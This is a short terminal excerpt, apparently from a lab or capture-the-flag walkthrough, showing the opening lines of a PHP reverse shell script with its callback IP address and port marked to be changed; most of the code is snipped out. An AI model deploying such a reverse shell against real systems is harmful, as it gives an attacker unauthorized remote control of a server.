$ head -n 60 php-reverse-shell.php
<?php
<SNIP>
set_time_limit (0);
$VERSION = "1.0";
$ip = '10.10.14.101'; // CHANGE THIS
$port = 4455; // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
<SNIP>
